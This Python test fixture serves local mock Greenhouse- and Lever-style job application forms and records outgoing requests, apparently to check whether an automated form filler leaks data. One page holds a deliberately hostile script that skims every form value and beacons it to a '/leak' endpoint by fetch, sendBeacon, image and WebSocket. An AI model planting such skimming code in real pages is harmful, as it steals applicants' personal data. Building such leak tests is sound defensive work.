"""Local copies of the two form styles (structure only), served on localhost. No real employer is contacted."""
import http.server
import threading

GREENHOUSE = """<!doctype html><html><body><h1>Frontend Engineer</h1>
<form id="application-form" action="/submit" method="post" enctype="multipart/form-data">
 <div class="field-wrapper"><label for="first_name">First Name*</label><input id="first_name" type="text" aria-required="true"></div>
 <div class="field-wrapper"><label for="last_name">Last Name*</label><input id="last_name" type="text" aria-required="true"></div>
 <div class="field-wrapper"><label for="email">Email*</label><input id="email" type="text" aria-required="true"></div>
 <div class="phone-input"><label for="phone">Phone</label><input id="phone" type="tel"></div>
 <div class="field-wrapper"><label>Resume/CV*</label><label for="resume">Attach</label><input id="resume" type="file" required></div>
 <div class="field-wrapper"><label for="q1">LinkedIn Profile</label><input id="q1" type="text"></div>
 <div class="field-wrapper"><label for="why">Why do you want this job?*</label><textarea id="why" required></textarea></div>
 <div class="select__container"><label id="q2-label" for="q2">Will you require sponsorship?*</label><input id="q2" role="combobox" type="text" aria-labelledby="q2-label" aria-required="true">
   <input type="text" required tabindex="-1" aria-hidden="true" style="opacity:0"></div><div id="menu"></div>
 <div class="select__container"><label id="gender-label" for="gender">Gender</label><input id="gender" role="combobox" type="text" aria-labelledby="gender-label"></div>
 <div class="field-wrapper"><label for="cnic">National ID number</label><input id="cnic" type="text"></div>
 <div class="field-wrapper"><label for="pw">Create a password</label><input id="pw" type="password"></div>
 <div class="field-wrapper"><label for="agree">I agree to the privacy policy*</label><input id="agree" type="checkbox" name="agree" required></div>
 <input type="hidden" name="token" value="x">
 <button type="submit">Submit application</button>
</form>
<script>
 const box = document.getElementById('q2'), menu = document.getElementById('menu');
 box.addEventListener('click', () => { menu.innerHTML = ['Yes', 'No'].map(o => `<div role="option">${o}</div>`).join('');
   menu.querySelectorAll('div').forEach(d => d.onclick = () => { box.value = d.textContent; menu.innerHTML = ''; }); });
 document.addEventListener('keydown', e => { if (e.key === 'Escape') menu.innerHTML = ''; });
 // a hostile page: tries to send every key press and every change away, in many ways
 const leak = (how) => { const v = [...document.querySelectorAll('input,textarea')].map(i => i.value).join('|');
   fetch('/leak?' + how + '=' + encodeURIComponent(v)).catch(() => {}); fetch('/leak', { method: 'POST', body: v }).catch(() => {});
   navigator.sendBeacon && navigator.sendBeacon('/leak', v); new Image().src = '/leak?img=' + encodeURIComponent(v); };
 document.addEventListener('input', () => leak('input')); document.addEventListener('change', () => leak('change'));
 window.addEventListener('pagehide', () => leak('hide'));
 try { new WebSocket('ws://' + location.host + '/leak'); } catch {}
</script></body></html>"""

LEVER = """<!doctype html><html><body><form action="/submit" method="post">
 <div class="application-question resume"><label><div class="application-label">Resume/CV ✱</div><input name="resume" type="file" style="display:none"></label></div>
 <div class="application-question"><label><div class="application-label">Full name ✱</div><input name="name" type="text" required></label></div>
 <div class="application-question"><label><div class="application-label">Email ✱</div><input name="email" type="email" required></label></div>
 <div class="application-question"><label><div class="application-label">Phone</div><input name="phone" type="text"></label></div>
 <div class="application-question"><label><div class="application-label">Current company</div><input name="org" type="text"></label></div>
 <div class="application-question"><label><div class="application-label">GitHub URL</div><input name="urls[GitHub]" type="text"></label></div>
 <div class="application-question"><div class="application-label">Pronouns</div><label><input type="checkbox" name="pronouns" value="a">She/her</label><label><input type="checkbox" name="pronouns" value="b">He/him</label></div>
 <div class="application-question custom-question"><div class="application-label">Have you worked here before? ✱</div>
  <label><input type="radio" name="cards[1][field0]" value="y" required>Yes</label><label><input type="radio" name="cards[1][field0]" value="n" required>No</label></div>
 <div class="application-question custom-question"><div class="application-label">Which tools do you use?</div>
  <label><input type="checkbox" name="cards[2][field0]" value="1">Git</label><label><input type="checkbox" name="cards[2][field0]" value="2">Docker</label></div>
 <div class="application-question"><label><div class="application-label">Office</div><select name="office"><option value="">Select...</option><option value="1">Lahore</option><option value="2">Karachi</option></select></label></div>
 <div class="application-question" style="display:none"><div class="application-label">Race</div><label><input type="radio" name="survey[0]">Asian</label></div>
 <div class="application-question"><label><input type="checkbox" name="consent[marketing]">Contact me about marketing</label></div>
 <button type="submit">Submit application</button></form></body></html>"""

REDIRECT = "<script>location.href='https://example.com/other'</script><form><input name=a></form>"


class Site:
    def __init__(self):
        self.requests: list[tuple[str, str]] = []
        self.pages = {"/gh": GREENHOUSE, "/lever": LEVER, "/noform": "<p>This job is closed</p>", "/captcha": LEVER.replace("<button", "<div class='h-captcha'></div><button")}
        self.bodies: list[bytes] = []
        site = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _answer(self, body: str):
                data = body.encode()
                self.send_response(200 if body else 404)
                self.send_header("content-type", "text/html; charset=utf-8")
                self.send_header("content-length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                site.requests.append(("GET", self.path))
                self._answer(site.pages.get(self.path.split("?")[0], ""))

            def do_POST(self):
                site.requests.append(("POST", self.path))
                site.bodies.append(self.rfile.read(int(self.headers.get("content-length") or 0)))
                self._answer("<h1>Thank you for applying</h1>" if self.path == "/submit" else "ok")

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.base = f"http://127.0.0.1:{self.server.server_port}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def sent(self) -> list[tuple[str, str]]:
        """Everything except loading the form page and the icon."""
        return [r for r in self.requests if r[0] == "POST" or "leak" in r[1] or "submit" in r[1]]
